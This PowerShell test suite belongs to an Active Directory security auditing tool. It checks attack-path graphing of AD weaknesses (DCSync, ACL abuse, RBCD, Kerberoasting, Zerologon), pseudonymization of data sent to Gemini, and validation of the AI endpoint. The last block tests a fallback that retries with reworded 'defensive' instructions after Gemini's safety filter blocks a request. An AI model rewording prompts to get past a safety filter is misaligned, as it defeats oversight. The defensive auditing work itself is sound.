$printHost = $r.Index.Computers | Where-Object samAccountName -eq 'SRV-PRINT01$' | Select-Object -First 1
$udGraph = Get-AttackGraph -Snapshot $demo -Index $r.Index -PrivMap $r.PrivMap -Findings @(
    [PSCustomObject]@{ Type = 'unconstrained_delegation'; Object = 'SRV-PRINT01$'; ObjectType = 'computer'; ObjectDn = $printHost.distinguishedName; Severity = 'High'; Detail = 'x' }
    [PSCustomObject]@{ Type = 'dangerous_ace_anywhere'; Object = 'MOOSEBANK\someone'; ObjectType = 'acl'; ObjectDn = $printHost.distinguishedName; Severity = 'High'; Detail = "GenericWrite over computer 'SRV-PRINT01$'." })
Assert-True ((GEdge $udGraph 'MOOSEBANK\someone' 'SRV-PRINT01$' 'ACL path (GenericWrite)').Count -eq 1) 'attack graph: a right over an unconstrained-delegation host is a hop to it'
# Password quality: a breached Tier 0 password and a Tier 0 password shared with a normal account.
$demoPq = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$demoPq | Add-Member -NotePropertyName passwordQuality -NotePropertyValue ([PSCustomObject]@{ duplicatePasswordGroups = @(, @('adm.verdi', 'user003')); breachedPassword = @('svc_backup', 'user004', 'svc_iis_deleg'); emptyPassword = @(); defaultOrUsernamePassword = @() }) -Force
$pqGraph = Get-AttackGraph -Snapshot $demoPq -Index $r.Index -PrivMap $r.PrivMap -Findings $r.Findings
Assert-True ((GEdge $pqGraph 'Any domain user' 'T0' 'Breached password (svc_backup)').Count -eq 1 -and -not (GEdge $pqGraph 'Any domain user' 'T0' '*user004*').Count -and (GEdge $pqGraph 'user003' 'T0' 'Same password as adm.verdi').Count -eq 1) 'attack graph: breached Tier 0 password and a shared Tier 0 password are paths; a breached normal account is not'
Assert-True ((GEdge $pqGraph 'Any domain user' 'svc_iis_deleg' 'Breached password').Count -eq 1) 'attack graph: a breached password on an account that already has a path makes the entry box the start of it'
# Several hits of one ACL check on one principal are one finding, and the map needs them all: the
# hop that leads somewhere is often not the first one, and keeping only that one turned a real
# chain into a single dashed "leads nowhere known" arrow.
$mergedRaw = @(
    [PSCustomObject]@{ Severity = 'Critical'; Type = 'dcsync_rights'; Title = 't'; Category = 'Permissions'; Object = "MOOSEBANK\$($hopC.samAccountName)"; ObjectType = 'acl'; ObjectDn = ''; Detail = 'DCSync.'; Mitre = '' }
    [PSCustomObject]@{ Severity = 'High'; Type = 'dangerous_ace_anywhere'; Title = 't'; Category = 'Permissions'; Object = 'MOOSEBANK\Helpdesk'; ObjectType = 'acl'; ObjectDn = $plainUser.distinguishedName; Detail = "GenericAll over user '$($plainUser.samAccountName)'."; Mitre = '' }
    [PSCustomObject]@{ Severity = 'High'; Type = 'dangerous_ace_anywhere'; Title = 't'; Category = 'Permissions'; Object = 'MOOSEBANK\Helpdesk'; ObjectType = 'acl'; ObjectDn = $hopC.distinguishedName; Detail = "WriteDacl over user '$($hopC.samAccountName)'."; Mitre = '' }
)
$mergedFind = @(Sort-FindingsStable -Findings $mergedRaw -Catalog $script:CheckCatalog)
$mAcl = @($mergedFind | Where-Object { $_.Type -eq 'dangerous_ace_anywhere' })
Assert-True ($mAcl.Count -eq 1 -and @($mAcl[0].ObjectDns).Count -eq 2 -and "$($mAcl[0].ObjectDn)" -eq "$($plainUser.distinguishedName)") 'a merged finding keeps every object it was raised over; ObjectDn stays the first one'
$mGraph = Get-AttackGraph -Snapshot $demo -Index $r.Index -PrivMap $r.PrivMap -Findings $mergedFind
$mLvl = @{}; foreach ($n in $mGraph.Nodes) { $mLvl[($n.Label -split '\\')[-1]] = $n.Level }
Assert-True ((GEdge $mGraph 'MOOSEBANK\Helpdesk' "MOOSEBANK\$($hopC.samAccountName)" 'ACL path (WriteDacl)').Count -eq 1 -and @($mGraph.Edges | Where-Object { $_.Unverified }).Count -eq 0) 'attack graph: the hop hidden in the second hit of a merged ACL finding is drawn, and not as an assumption'
Assert-True ($mLvl['Helpdesk'] -eq 1 -and $mLvl['hd.operator1'] -eq 2) "attack graph: the group members inherit the whole merged chain (got $($mLvl['Helpdesk'])/$($mLvl['hd.operator1']))"
# A principal of another domain that happens to share a name with a local object is not that object.
$fgnFindings = @(
    [PSCustomObject]@{ Type = 'privileged_foreign_member'; Object = "PARTNER\$($plainUser.samAccountName)"; ObjectType = 'user'; ObjectDn = ''; Severity = 'High'; Detail = 'foreign Tier 0 member' }
    [PSCustomObject]@{ Type = 'dangerous_ace_anywhere'; Object = 'MOOSEBANK\someone'; ObjectType = 'acl'; ObjectDn = $plainUser.distinguishedName; Severity = 'High'; Detail = "GenericAll over user '$($plainUser.samAccountName)'." }
)
$fgnGraph = Get-AttackGraph -Snapshot $demo -Index $r.Index -PrivMap $r.PrivMap -Findings $fgnFindings
Assert-True (@($fgnGraph.Edges | Where-Object { $_.To -ge 0 }).Count -eq 0 -and @($fgnGraph.Edges | Where-Object { $_.Unverified }).Count -eq 1) 'attack graph: a principal of another domain with the same short name is not a hop target'
# One arrow per source, technique and destination; a verified step wins over an assumed one.
$dupGs = New-GraphState
$dupNode = Add-GraphNode $dupGs 'dup.user' 'user' 'Medium'
Add-GraphEdge $dupGs $dupNode $null 'ACL path' 'High' $true
Add-GraphEdge $dupGs $dupNode $null 'ACL path' 'Medium' $false
$dupDone = Complete-AttackGraph $dupGs
Assert-True (@($dupDone.Edges).Count -eq 1 -and -not $dupDone.Edges[0].Unverified) 'attack graph: the same step is one arrow, a verified one beating an assumed one'
# Nested groups: the people are rarely in the group that holds the right.
$nestSnap = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$nestInner = @($nestSnap.groups | Where-Object { $_.name -eq 'ServiceAccounts-PSO' })[0]
$nestOuter = @($nestSnap.groups | Where-Object { $_.name -eq 'Helpdesk' })[0]
$nestOuter.members = @(@($nestOuter.members) + @($nestInner.distinguishedName))
$nestInner.members = @(@($nestInner.members) + @($nestOuter.distinguishedName))   # and a loop back
$rNest = Invoke-Analysis $nestSnap
$nestGraph = Get-AttackGraph -Snapshot $nestSnap -Index $rNest.Index -PrivMap $rNest.PrivMap -Findings $rNest.Findings
$nestLvl = @{}; foreach ($n in $nestGraph.Nodes) { $nestLvl[($n.Label -split '\\')[-1]] = $n.Level }
Assert-True ((GEdge $nestGraph 'ServiceAccounts-PSO' 'MOOSEBANK\Helpdesk' 'Member of Helpdesk').Count -eq 1 -and (GEdge $nestGraph 'svc_web' 'ServiceAccounts-PSO' 'Member of ServiceAccounts-PSO').Count -eq 1 -and $nestLvl['svc_web'] -eq 2) "attack graph: a group nested in a source group carries the path on to its own members (svc_web at $($nestLvl['svc_web']) hops)"
Assert-True (-not (GEdge $nestGraph 'MOOSEBANK\Helpdesk' 'ServiceAccounts-PSO' 'Member of*').Count) 'attack graph: a circular nesting does not draw an arrow back up its own chain'
# RBCD: the attacker is the principal allowed to act on the target, which the detail names.
$evilPc = @($graph.Nodes | Where-Object { $_.Label -eq 'EVILPC$' })
Assert-True ((GEdge $graph 'EVILPC$' 'DC01$' 'Allowed to act on it (RBCD)').Count -eq 1 -and $evilPc.Count -eq 1 -and $evilPc[0].Level -eq 1) 'attack graph: the computer allowed to act on a DC through RBCD is one hop behind it'
# Entry points added with the host checks: Zerologon, coercion relayed to LDAP, GPO and SYSVOL
# secrets, a GPO that hands local Administrators to everyone, DSRM over the network.
Assert-True ((GEdge $graph 'Any domain user' 'T0' 'Zerologon*').Count -eq 1 -and (GEdge $graph 'Any domain user' 'T0' 'Coerce a DC, relay to LDAP*').Count -eq 1) 'attack graph: a weak Netlogon secure channel and coercion relayed to LDAP are entry points to Tier 0'
Assert-True (@((GEdge $graph 'Default Domain Policy' 'T0' 'Autologon password*') | Where-Object { $_.Unverified }).Count -eq 1 -and @((GEdge $graph 'mapdrives.bat' 'T0' 'Password in a SYSVOL script') | Where-Object { $_.Unverified }).Count -eq 1 -and (GEdge $graph 'Any domain user' 'mapdrives.bat' 'Read SYSVOL').Count -eq 1) 'attack graph: autologon and SYSVOL script passwords are dashed paths that any user can read'
Assert-True (@((GEdge $graph 'Workstation Baseline: local Administrators' 'T0' 'Local admin by GPO') | Where-Object { $_.Unverified }).Count -eq 1 -and (GEdge $graph 'Any domain user' 'Workstation Baseline: local Administrators' 'Already in the group').Count -eq 1 -and -not @($graph.Nodes | Where-Object { $_.Label -like '*local Remote Desktop Users' }).Count) 'attack graph: a GPO that makes a broad group local admin is a path (dashed off the DC OU); local RDP users is not'
Assert-True (@((GEdge $graph 'dc02.moosebank.local' 'T0' 'DSRM*') | Where-Object { $_.Unverified }).Count -eq 1 -and -not (GEdge $graph 'RODC01' 'T0' 'RODC allowed*').Count) 'attack graph: DSRM over the network is a dashed path; "may cache Tier 0" gives way to what the RODC already caches'
Assert-True ((GEdge $graph 'Any domain user' 'svc_iis_deleg' 'Kerberoast').Count -eq 1 -and -not @($graph.Nodes | Where-Object { $_.Label -eq 'svc_web' }).Count) 'attack graph: a kerberoastable account that already has a path starts at the entry box; one without a path is not drawn'
# The AI gets the same distinction as the map: an assumed step says so.
$pathLines = @(Get-AttackPathLines -Findings $r.Findings -Pz $null -Max 200)
Assert-True (@($pathLines | Where-Object { $_ -match 'Tier 0 \(assumed\)  via Password in a SYSVOL script' }).Count -eq 1 -and @($pathLines | Where-Object { $_ -match '  Tier 0  via Kerberoastable Tier 0' }).Count -ge 1) 'AI input: an assumed step toward Tier 0 says so, a shown one does not'
$gKeys1 = (@($graph.Edges | ForEach-Object { $_.EdgeKey }) -join '|'); $gKeys2 = (@((Get-AttackGraph -Snapshot $demo -Index $r.Index -PrivMap $r.PrivMap -Findings $r.Findings).Edges | ForEach-Object { $_.EdgeKey }) -join '|')
Assert-True ($gKeys1 -eq $gKeys2) 'attack graph is deterministic'
Assert-True ($html -match "font-weight='700'>Any domain user</text>" -and $html -match 'The dark box <b>Any domain user</b>') 'attack map draws the entry box dark and explains it'

# ------------------------------------------------------------------ one finding per Type + Object
Write-Host "[finding keys]"
$dupKeys = { param($F) @($F | Group-Object { "$($_.Type)|$($_.Object)".ToLowerInvariant() } | Where-Object { $_.Count -gt 1 } | ForEach-Object { $_.Name }) }
Assert-True ((& $dupKeys $r.Findings).Count -eq 0) "demo: Type + Object unique (dupes: $((& $dupKeys $r.Findings) -join ', '))"
# Administrator in both Schema Admins and Enterprise Admins, the usual forest root: one finding, both groups named.
$dupSnap = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$schemaGrp = $dupSnap.groups | Where-Object { $_.sid -match '-518$' }
$schemaGrp.members = @('CN=Administrator,CN=Users,DC=moosebank,DC=local')
$rDup = Invoke-Analysis $dupSnap
$seaAdmin = @($rDup.Findings | Where-Object { $_.Type -eq 'schema_enterprise_admins_populated' -and $_.Object -eq 'Administrator' })
Assert-True ($seaAdmin.Count -eq 1 -and $seaAdmin[0].Detail -match 'Schema Admins via' -and $seaAdmin[0].Detail -match 'Enterprise Admins via' -and (& $dupKeys $rDup.Findings).Count -eq 0) "Administrator in Schema and Enterprise Admins: one finding naming both groups (got $($seaAdmin.Count): $($seaAdmin.Detail -join ' || '))"
# Several hits on one object from any check: merged, worst severity, every detail, same result in any emission order.
$mk = { param($Sev, $Det) [PSCustomObject]@{ Severity = $Sev; Type = 'replication_failures'; Title = 't'; Category = 'c'; Object = 'DC01'; ObjectType = 'dc'; ObjectDn = ''; Detail = $Det; Mitre = '' } }
$mA = @(Merge-DuplicateFindings -Findings @((& $mk 'Medium' 'partner DC02 failed'), (& $mk 'High' 'partner DC03 failed'), ([PSCustomObject]@{ Severity = 'Low'; Type = 'replication_stale'; Title = 't'; Category = 'c'; Object = 'DC01'; ObjectType = 'dc'; ObjectDn = ''; Detail = 'x'; Mitre = '' })))
$mB = @(Merge-DuplicateFindings -Findings @((& $mk 'High' 'partner DC03 failed'), (& $mk 'Medium' 'partner DC02 failed')))
Assert-True ($mA.Count -eq 2 -and $mA[0].Severity -eq 'High' -and $mA[0].Detail -eq '2 hits: partner DC02 failed | partner DC03 failed' -and $mB[0].Detail -eq $mA[0].Detail) "duplicate findings merged with the worst severity, in a fixed order (got $($mA[0].Severity): $($mA[0].Detail))"

# ------------------------------------------------------------------ not evaluated: tombstone lifetime, schema probes
$tsSnap = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$tsSnap.domain.PSObject.Properties.Remove('tombstoneLifetime')
$tsSnap.meta.collectionErrors = @(@($tsSnap.meta.collectionErrors) + @([PSCustomObject]@{ section = 'domain.dsHeuristics'; message = 'Access denied (synthetic)' }, [PSCustomObject]@{ section = 'schema.keyCredentialLink'; message = 'Timeout (synthetic)' }) | Where-Object { $_ })
$rTs = Invoke-Analysis $tsSnap
$neTs = @{}; foreach ($n in $rTs.NotEvaluated) { $neTs[$n.Type] = $n.Reason }
Assert-True (-not (Has $rTs 'tombstone_lifetime_low' 'moosebank.local') -and $neTs['tombstone_lifetime_low'] -match 'Directory Service object could not be read') "tombstone lifetime unread: not evaluated, not clean (got: $($neTs['tombstone_lifetime_low']))"
Assert-True ($neTs.ContainsKey('shadow_credentials_present') -and -not $neTs.ContainsKey('laps_not_deployed')) 'a failed KeyCredentialLink probe marks Shadow Credentials not evaluated, not LAPS'

# ------------------------------------------------------------------ AD CS: a template without EKU, read as null
$ekuSnap = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$esc2 = $ekuSnap.adcs.templates | Where-Object { $_.displayName -eq 'Moose ESC2 AnyPurpose' }
$esc2.ekus = $null
$rEku = Invoke-Analysis $ekuSnap
Assert-True (@($rEku.Findings | Where-Object { $_.Type -eq 'adcs_esc2' -and $_.Object -eq 'Moose ESC2 AnyPurpose' -and $_.Detail -match 'no EKU' }).Count -eq 1) 'ESC2: a template whose EKU list reads as null is a no-EKU template'

# ------------------------------------------------------------------ SYSVOL write rights
Assert-True ((Test-FsRightsWrite 'Modify, Synchronize') -and (Test-FsRightsWrite 'Write, ReadAndExecute, Synchronize') -and (Test-FsRightsWrite '268435456') -and (Test-FsRightsWrite 'CreateFiles')) 'SYSVOL: Modify, Write, GENERIC_ALL and CreateFiles are write rights'
Assert-True (-not (Test-FsRightsWrite 'WriteAttributes, Synchronize') -and -not (Test-FsRightsWrite 'WriteExtendedAttributes') -and -not (Test-FsRightsWrite 'ReadAndExecute, Synchronize') -and -not (Test-FsRightsWrite '-1610612736')) 'SYSVOL: attribute-only and read/execute rights are not'
Assert-True ((Get-SevPill '<b>x</b>') -notmatch '<b>' -and (Get-SevPill 'High') -match 'sev-pill-high') 'severity pill encodes a value read back from an earlier CSV'

# ------------------------------------------------------------------ AI
# IDWOLF_GEMINI_BASEURL decides where the prompt and the API key go, so it is validated before the
# call: absolute http(s), no credentials, no query, and plain http only to a loopback address.
# (The refusals below print their reason: that output is the expected behaviour, not a failure.)
Write-Host "[ai endpoint]"
$oldBase = $env:IDWOLF_GEMINI_BASEURL
$env:IDWOLF_GEMINI_BASEURL = ''
Assert-True ((Get-GeminiBaseUrl) -eq 'https://generativelanguage.googleapis.com') 'AI endpoint: unset variable keeps the Google endpoint'
foreach ($bad in 'notaurl', 'ftp://host/x', 'http://gw.corp.local', 'https://user:pw@gw.corp.local', 'https://gw.corp.local/v1?key=1') {
    $env:IDWOLF_GEMINI_BASEURL = $bad
    Assert-True ($null -eq (Get-GeminiBaseUrl)) "AI endpoint: '$bad' is refused, nothing is sent"
}
$env:IDWOLF_GEMINI_BASEURL = 'https://gateway.corp.local:8443/'
Assert-True ((Get-GeminiBaseUrl) -eq 'https://gateway.corp.local:8443') 'AI endpoint: an https gateway is allowed, trailing slash dropped'
$env:IDWOLF_GEMINI_BASEURL = 'http://127.0.0.1:8080'
Assert-True ((Get-GeminiBaseUrl) -eq 'http://127.0.0.1:8080') 'AI endpoint: plain http is allowed to a loopback test endpoint'
$env:IDWOLF_GEMINI_BASEURL = $oldBase

Write-Host "[ai pseudonymization]"
$script:RefDate = ConvertTo-UtcDate $demo.meta.collectedAtUtc
$pz = New-Pseudonymizer -Snapshot $demo -Index $r.Index
$prompt = New-AiPrompt -Findings $r.Findings -Pz $pz -Snapshot $demo -Score $score -Comparison $cmp -NotEvaluated $r.NotEvaluated
Assert-True (@(Test-AiLeak -Pz $pz -Text $prompt).Count -eq 0) "leak check clean: $((Test-AiLeak -Pz $pz -Text $prompt) -join ', ')"
foreach ($secret in 'moosebank', 'MOOSEBANK', 'adm.rossi', 'svc_sql_admin', 'SRV-BACKUP01', 'sql01', 'app01', 'DC01', 'S-1-5-21-1111111111', 'partner.example', 'PSO-Admins', 'ext.admin', 'Groups.xml', 'Workstation Baseline', 'Inventory', 'fs01', 'dc-tools', '10.0.0.12',
    # Objects the 1.15 checks put in a finding: an SPN carries a host name, an OU finding carries
    # a whole DN, and the AD FS and Cert Publishers findings carry account names.
    'svc_adfs', 'ServiceAccounts', 'krbtgt_55555', 'CA01', 'SRV-WEB01', 'adm.gialli', 'SRV-OLD2008') {
    Assert-True ($prompt.IndexOf($secret, [StringComparison]::OrdinalIgnoreCase) -lt 0) "prompt must not contain '$secret'"
}
foreach ($kept in 'Domain Admins', 'krbtgt', 'Administrator', 'privileged_kerberoastable') {
    Assert-True ($prompt.Contains($kept)) "prompt keeps well-known '$kept'"
}
# Names that are not accounts: AD CS templates, issuance policies, OUs, SCCM sites.
$findText = (@($r.Findings | ForEach-Object { "$($_.Object) $($_.Detail)" }) -join "`n")
foreach ($secret in 'Moose ESC13 PolicyLink', 'High Assurance Policy') {
    Assert-True ($findText.Contains($secret) -and $prompt.IndexOf($secret, [StringComparison]::OrdinalIgnoreCase) -lt 0) "prompt must not contain '$secret' (it is in the findings)"
}
Assert-True ($pz.Forward.ContainsKey('MooseESC13') -and $pz.Forward.ContainsKey('MB1') -and $pz.Forward.ContainsKey('Tier0') -and $pz.Forward.ContainsKey('Admins')) 'pseudonymizer registers template, SCCM site and OU names'
# An OU called "Admins" is tokenized on its own, while "Domain Admins" stays whole.
$ouTok = $pz.Forward['Admins']
Assert-True ((Protect-AiText $pz "Member of Domain Admins; over organizationalUnit 'Admins'.") -eq "Member of Domain Admins; over organizationalUnit '$ouTok'.") "well-known names shielded from shorter tokens (got: $(Protect-AiText $pz "Member of Domain Admins; over organizationalUnit 'Admins'."))"
# A real name that is also a word of a check title: not a leak in the title, a leak in a detail.
$ttl = $script:CheckCatalog['privileged_group_oversized'].Title
$word = @($ttl -split '\s+' | Where-Object { $_ -match '^[A-Za-z]{5,}$' })[0]
$pzWord = [PSCustomObject]@{ Forward = @{ $word = 'OU-99' }; Ordered = @($word); DomainSuffixes = @() }
Assert-True (@(Test-AiLeak -Pz $pzWord -Text "## [High] privileged_group_oversized: $ttl (2 object(s))").Count -eq 0 -and @(Test-AiLeak -Pz $pzWord -Text "- [High] x: over organizationalUnit '$word'.").Count -eq 1) "leak check looks past the tool's own text ('$word' in a title), not past a detail"
# Builtin names like "Users" stay as they are, or the leak check trips on "Domain Users".
$pzKeep = New-Pseudonymizer -Snapshot $demo -Index $r.Index
Assert-True (-not $pzKeep.Forward.ContainsKey('Users')) 'builtin group Users is kept, not tokenized'
$leakSample = 'Member of Domain Users and Users; Domain Admins.'
Assert-True (@(Test-AiLeak -Pz $pzKeep -Text $leakSample).Count -eq 0) 'no false-positive leak on kept builtin/well-known names'
$tok = $pz.Forward['svc_sql_admin']
Assert-True ((Unprotect-AiText $pz "Rotate $tok and HOST-1`$ now") -eq 'Rotate svc_sql_admin and SRV-BACKUP01$ now') 'token round trip (incl. computer $)'
$fake = [PSCustomObject]@{
    executive_summary = "Critical exposure around $tok."
    remediation_plan = @(
        [PSCustomObject]@{ title = '1. Fix delegation'; checks = @('rbcd_configured', 'not_a_real_check'); objects = @($tok); rationale = 'r'; effort = 'LOW'; caveats = 'c' }
        [PSCustomObject]@{ title = 'Invented'; checks = @('made_up'); objects = @(); rationale = 'x'; effort = 'high'; caveats = '' }
    )
    quick_wins = @('a', 'b'); monitoring = @([PSCustomObject]@{ checks = @('kerberoastable_user'); event_ids = @('4769', 'abc'); guidance = 'g' })
    attack_paths = @([PSCustomObject]@{ title = 'Service account to DA'; severity = 'Critical'; steps = @("$tok -> SPN", 'Tier 0'); narrative = "Crack $tok offline." })
    remediation_scripts = @(
        [PSCustomObject]@{ check = 'rbcd_configured'; powershell = "Set-ADComputer $tok -Clear msDS-AllowedToActOnBehalfOfOtherIdentity"; caveats = 'verify first' }
        [PSCustomObject]@{ check = 'not_a_real_check'; powershell = 'Remove-Everything'; caveats = 'x' }
    )
    triage = @(
        [PSCustomObject]@{ rank = 2; checks = @('kerberoastable_user'); objects = @($tok); rationale = 'crackable' }
        [PSCustomObject]@{ rank = 1; checks = @('rbcd_configured'); objects = @(); rationale = 'direct to DC' }
        [PSCustomObject]@{ rank = 3; checks = @('made_up'); objects = @(); rationale = 'drop me' }
    )
    known_exploitation = @(
        [PSCustomObject]@{ checks = @('kerberoastable_user'); vector = 'Kerberoasting'; public = 'Widely reported in ransomware intrusions.'; relevance = "$tok has an SPN." }
        [PSCustomObject]@{ checks = @('made_up'); vector = 'Invented'; public = 'x'; relevance = 'x' }
    )
    compromise_assessment = [PSCustomObject]@{ verdict = 'LIKELY'; starting_point = 'any domain user'; summary = "Through $tok."
        chains = @(
            [PSCustomObject]@{ title = 'Roast then DA'; starting_point = "$tok"; confidence = 'HIGH'; checks = @('kerberoastable_user', 'made_up', 'privileged_kerberoastable'); objects = @($tok); narrative = "Rotate $tok to break it."
                links = @(
                    [PSCustomObject]@{ check = 'kerberoastable_user'; objects = @($tok); gives = "the password of $tok"; evidence = 'shown'; assumption = '' }
                    [PSCustomObject]@{ check = 'made_up'; objects = @(); gives = 'invented'; evidence = 'shown'; assumption = '' }
                    [PSCustomObject]@{ check = 'privileged_kerberoastable'; objects = @($tok); gives = 'Domain Admin'; evidence = 'Assumed'; assumption = 'the password is weak' }
                )
                break_point = [PSCustomObject]@{ check = 'kerberoastable_user'; why = "a long random password on $tok" } }
            [PSCustomObject]@{ title = 'Invented chain'; checks = @('made_up'); objects = @(); narrative = 'x' }
        ) }
    rejected_chains = @([PSCustomObject]@{ title = 'Relay to the CA'; checks = @('adcs_esc8', 'made_up'); reason = "Web enrollment on HOST-1`$ is off." })
    verify_next = @([PSCustomObject]@{ question = "Is $tok still in use?"; checks = @('kerberoastable_user') }, [PSCustomObject]@{ question = ''; checks = @() })
}
$geminiReply = Get-GeminiReplyText ('{"candidates":[{"content":{"parts":[{"text":"x","thought":true},{"text":"{\"a\": [1,"},{"text":" 2]}"}]},"finishReason":"STOP"}]}' | ConvertFrom-Json)
Assert-True ($geminiReply.Text -eq '{"a": [1, 2]}' -and $geminiReply.FinishReason -eq 'STOP') 'Gemini reply split over several parts is joined, thought parts skipped'
$ai = ConvertFrom-AiResponse -Raw $fake -Pz $pz -Findings $r.Findings -Model 'test'
Assert-True (@($ai.RemediationPlan).Count -eq 1) 'plan items referencing only unknown checks are dropped'
Assert-True ((@($ai.RemediationPlan)[0].Checks -join ',') -eq 'rbcd_configured') 'unknown check ids removed from plan item'
Assert-True (@($ai.RemediationPlan)[0].Title -eq 'Fix delegation' -and @($ai.RemediationPlan)[0].Effort -eq 'low') 'numbering stripped, effort normalized'
Assert-True ($ai.ExecutiveSummary -eq 'Critical exposure around svc_sql_admin.') 'summary de-tokenized'
Assert-True ((@($ai.Monitoring)[0].EventIds -join ',') -eq '4769') 'non-numeric event ids dropped'
# New AI sections
Assert-True (@($ai.AttackPaths).Count -eq 1 -and $ai.AttackPaths[0].Narrative -eq 'Crack svc_sql_admin offline.') 'attack path parsed and de-tokenized'
Assert-True (@($ai.AttackPaths)[0].Steps[0] -eq 'svc_sql_admin -> SPN') 'attack path steps de-tokenized'
Assert-True (@($ai.RemediationScripts).Count -eq 1) 'remediation script with unknown check dropped'
Assert-True (@($ai.RemediationScripts)[0].PowerShell -match 'Set-ADComputer svc_sql_admin') 'remediation script de-tokenized'
Assert-True (@($ai.Triage).Count -eq 2) 'triage drops unknown-check rows'
Assert-True (@($ai.Triage)[0].Rank -eq 1 -and (@($ai.Triage)[0].Checks -join ',') -eq 'rbcd_configured') 'triage sorted by rank'
Assert-True (@($ai.KnownExploitation).Count -eq 1 -and $ai.KnownExploitation[0].Relevance -eq 'svc_sql_admin has an SPN.') 'known exploitation: invented checks dropped, de-tokenized'
$cmpA = $ai.CompromiseAssessment
Assert-True ($cmpA.Verdict -eq 'likely' -and $cmpA.Summary -eq 'Through svc_sql_admin.' -and @($cmpA.Chains).Count -eq 1 -and ($cmpA.Chains[0].Checks -join ',') -eq 'kerberoastable_user,privileged_kerberoastable' -and $cmpA.Chains[0].Narrative -eq 'Rotate svc_sql_admin to break it.' -and $cmpA.Chains[0].StartingPoint -eq 'svc_sql_admin') 'compromise assessment: verdict normalized, invented checks and chains dropped, de-tokenized'
Assert-True (($prompt -match '(?m)^Recent attack vectors') -and ($prompt -match '(?m)^- kerberoastable_user: Kerberoasting') -and ($prompt -match '(?m)^- adcs_esc8: ') -and ($prompt -notmatch '(?m)^- badsuccessor_dmsa_create: ')) 'prompt lists only the fired checks tied to recent attacks'
# Chains checked locally: a link cannot be "shown" by a check that did not fire, "high" needs every link shown.
$ch0 = $cmpA.Chains[0]
Assert-True (@($ch0.Links).Count -eq 3 -and $ch0.Links[0].Evidence -eq 'shown' -and $ch0.Links[0].Gives -eq 'the password of svc_sql_admin' -and $ch0.Links[1].Check -eq '' -and $ch0.Links[1].Evidence -eq 'assumed' -and $ch0.Links[2].Evidence -eq 'assumed' -and $ch0.Links[2].Assumption -eq 'the password is weak') 'chain links: invented check demoted to assumed, evidence normalized, de-tokenized'
Assert-True ($ch0.Confidence -eq 'low' -and $ch0.BreakPoint.Check -eq 'kerberoastable_user' -and $ch0.BreakPoint.Why -eq 'a long random password on svc_sql_admin') 'chain claimed high with two assumed links is lowered; break point kept and de-tokenized'
Assert-True (@($ai.RejectedChains).Count -eq 1 -and ($ai.RejectedChains[0].Checks -join ',') -eq 'adcs_esc8' -and $ai.RejectedChains[0].Reason -eq 'Web enrollment on SRV-BACKUP01$ is off.') 'rejected chains: unknown checks dropped, de-tokenized'
Assert-True (@($ai.VerifyNext).Count -eq 1 -and $ai.VerifyNext[0].Question -eq 'Is svc_sql_admin still in use?') 'verify next: empty questions dropped, de-tokenized'
$aiHtmlV = ConvertTo-AiSectionHtml -AiResult $ai
Assert-True ($aiHtmlV -match 'confidence: low' -and $aiHtmlV -match 'shown by the findings' -and $aiHtmlV -match 'assumed</span>: the password is weak' -and $aiHtmlV -match 'Break it here' -and $aiHtmlV -match 'Chains considered and ruled out' -and $aiHtmlV -match 'Check by hand' -and $aiHtmlV -notmatch 'defensive-only') 'AI section shows links, evidence, break point, ruled-out chains and manual checks'
# The prompt says what could not be evaluated, so a gap is never read as a clean link.
$neTypes = @($r.NotEvaluated | ForEach-Object { $_.Type })
Assert-True ($neTypes.Count -eq 0 -or (($prompt -match '(?m)^Not evaluated \(') -and ($prompt -match "(?m)^- $([regex]::Escape($neTypes[0]))"))) "prompt lists the checks not evaluated ($($neTypes.Count))"
$pNe = New-AiPrompt -Findings $r.Findings -Pz $pz -Snapshot $demo -Score $score -NotEvaluated @([PSCustomObject]@{ Type = 'adcs_esc8' }, [PSCustomObject]@{ Type = 'krbtgt_password_old' }, [PSCustomObject]@{ Type = 'adcs_esc8' })
Assert-True ($pNe -match '(?m)^- krbtgt_password_old: krbtgt password not rotated\n- adcs_esc8: Web enrollment' -and ([regex]::Matches($pNe, '(?m)^- adcs_esc8: Web enrollment')).Count -eq 1) 'not-evaluated lines in catalog order, once each'
# De-tokenization works for any prefix the map knows (Entra too), and leaves the rest alone.
$pzT = [PSCustomObject]@{ Reverse = @{ 'UPN-3' = 'anna@contoso.example'; 'APP-12' = 'Payroll'; 'CAPOLICY-1' = 'Block legacy' } }
Assert-True ((Unprotect-AiText $pzT 'UPN-3 uses APP-12 (not APP-1), see CAPOLICY-1 and CVE-2025-1234.') -eq 'anna@contoso.example uses Payroll (not APP-1), see Block legacy and CVE-2025-1234.') 'Entra tokens de-tokenized; unknown tokens and CVE ids untouched'
Assert-True (-not $script:AiSystemPromptDefensive.Contains('Adversary') -and -not $script:AiSystemPromptDefensive.Contains('intruder') -and $script:AiSystemPromptDefensive.Contains('B. Evidence review') -and $script:AiSystemPrompt.Contains('B. Verification pass') -and -not $script:AiSystemPrompt.Contains('{{METHOD}}')) 'two variants of the instructions: the defensive one has no adversary wording'

# A safety refusal of the full instructions: one retry with the defensive ones, saved next to the report.
Write-Host "[ai fallback]"
& {
    $script:fakeBodies = New-Object System.Collections.Generic.List[string]
    $script:fakeReplies = New-Object System.Collections.Generic.Queue[string]
    function Invoke-HttpPostWithSpinner { param($Uri, $JsonBody, $Message, $TimeoutSeconds, $Headers) $script:fakeBodies.Add($JsonBody); [PSCustomObject]@{ StatusCode = 200; IsSuccess = $true; Body = $script:fakeReplies.Dequeue() } }
    $okReply = '{"candidates":[{"content":{"parts":[{"text":"{\"executive_summary\": \"ok\"}"}]},"finishReason":"STOP"}]}'
    $fbHtml = Join-Path $tmp 'fallback.html'
    $script:fakeReplies.Enqueue('{"promptFeedback":{"blockReason":"PROHIBITED_CONTENT"}}'); $script:fakeReplies.Enqueue($okReply)
    $c1 = Invoke-AiAnalysisWithFallback -UserPrompt 'input' -ApiKey 'k' -Model 'm' -MaxAttempts 1 -ReportPath $fbHtml 6>$null
    $b2 = if ($script:fakeBodies.Count -ge 2) { $script:fakeBodies[1] | ConvertFrom-Json } else { $null }
    $defFile = Join-Path $tmp 'fallback_ai_prompt_defensive.txt'
    Assert-True ($c1.Variant -eq 'defensive' -and $c1.Raw.executive_summary -eq 'ok' -and $script:fakeBodies.Count -eq 2 -and $b2.system_instruction.parts[0].text -eq $script:AiSystemPromptDefensive) 'blocked prompt: retried once with the defensive instructions'
